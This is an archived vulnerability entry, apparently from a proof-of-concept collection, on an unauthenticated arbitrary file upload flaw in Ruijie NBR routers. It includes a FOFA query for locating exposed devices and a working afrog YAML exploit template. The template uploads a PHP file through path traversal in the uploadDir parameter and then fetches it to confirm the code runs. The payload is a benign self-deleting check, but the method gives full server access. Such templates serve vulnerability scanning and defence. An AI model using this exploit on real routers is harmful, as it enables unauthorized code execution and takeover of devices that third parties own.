---
title: 'ruijie-nbr-fileupload: 锐捷 NBR 路由器 fileupload.php 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: 锐捷NBR
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-nbr-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/m9KzkssRFyjYD_qNcgJvlx8MPsHoWVHdCW7HD-eT3HVChEYYkMzRu4K3CePsFvTN_FaxtzL9MqMHShG-Xg3xSJsjS21QfWTS68Gy0B3ivlXDAbzsKifuNaeRgHJgt6TPN18nNKxJOQ
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E9%94%90%E6%8D%B7-NBR-%E8%B7%AF%E7%94%B1%E5%99%A8-fileupload.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7%20NBR%20%E8%B7%AF%E7%94%B1%E5%99%A8%20fileupload.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://github.com/ibaiw/2023Hvv/blob/main/%E9%94%90%E6%8D%B7%20NBR%20%E8%B7%AF%E7%94%B1%E5%99%A8%20fileupload.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ctfiot.com/133008.html
- https://cloud.baidu.com/article/2832100
- https://cn-sec.com/archives/3371903.html
- https://www.cnblogs.com/Domren/articles/19093295
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-nbr-fileupload.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2023-7330
- https://rfk0z.github.io/posts/Ruijie-NBR-router-fileupload-php-arbitrary-file-upload-vulnerability/
- https://www.vulncheck.com/advisories/ruijie-networks-nbr-routers-unauthenticated-arbitrary-file-upload-via-fileuploadphp
- https://github.com/advisories/GHSA-m5qv-5372-fh5j
---

# ruijie-nbr-fileupload: 锐捷 NBR 路由器 fileupload.php 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/m9KzkssRFyjYD_qNcgJvlx8MPsHoWVHdCW7HD-eT3HVChEYYkMzRu4K3CePsFvTN_FaxtzL9MqMHShG-Xg3xSJsjS21QfWTS68Gy0B3ivlXDAbzsKifuNaeRgHJgt6TPN18nNKxJOQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：锐捷NBR
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

锐捷 NBR 路由器 fileupload.php文件存在任意文件上传漏洞，攻击者通过漏洞可以上传任意文件到服务器获取服务器权限FOFA: app="Ruijie-NBR路由器"

## PoC

```yaml
id: ruijie-nbr-fileupload

info:
  name: 锐捷 NBR 路由器 fileupload.php 任意文件上传漏洞
  author: peiqi
  severity: high
  verified: true
  description: |
    锐捷 NBR 路由器 fileupload.php文件存在任意文件上传漏洞，攻击者通过漏洞可以上传任意文件到服务器获取服务器权限
    FOFA: app="Ruijie-NBR路由器"
  reference:
    - https://peiqi.wgpsec.org/wiki/iot/锐捷/锐捷%20NBR%20路由器%20fileupload.php%20任意文件上传漏洞.html
  tags: ruijie,fileupload
  created: 2023/08/10

set:
  r1: randomLowercase(6)
  r2: md5(r1)
rules:
  r0:
    request:
      method: POST
      path: /ddi/server/fileupload.php?uploadDir=../../321&name={{r1}}.php
      headers:
        Accept: text/plain, */*; q=0.01
        Content-Disposition: form-data; name="file"; filename="111.php"
        Content-Type: image/jpeg
      body: |
        <?php echo md5("{{r1}}");unlink(__FILE__);?>
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"jsonrpc"') 
  r1:
    request:
      method: GET
      path: /321/{{r1}}.php
    expression: response.status == 200 && response.body.bcontains(bytes(r2))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_ruijie-nbr-fileupload-锐捷-nbr-路由器-fileupload-php-任意文件上传漏洞.yaml`](../../pocs/2025/2025_ruijie-nbr-fileupload-锐捷-nbr-路由器-fileupload-php-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-nbr-fileupload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E9%94%90%E6%8D%B7-NBR-%E8%B7%AF%E7%94%B1%E5%99%A8-fileupload.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7%20NBR%20%E8%B7%AF%E7%94%B1%E5%99%A8%20fileupload.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://github.com/ibaiw/2023Hvv/blob/main/%E9%94%90%E6%8D%B7%20NBR%20%E8%B7%AF%E7%94%B1%E5%99%A8%20fileupload.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ctfiot.com/133008.html
- https://cloud.baidu.com/article/2832100
- https://cn-sec.com/archives/3371903.html
- https://www.cnblogs.com/Domren/articles/19093295
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-nbr-fileupload.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2023-7330
- https://rfk0z.github.io/posts/Ruijie-NBR-router-fileupload-php-arbitrary-file-upload-vulnerability/
- https://www.vulncheck.com/advisories/ruijie-networks-nbr-routers-unauthenticated-arbitrary-file-upload-via-fileuploadphp
- https://github.com/advisories/GHSA-m5qv-5372-fh5j
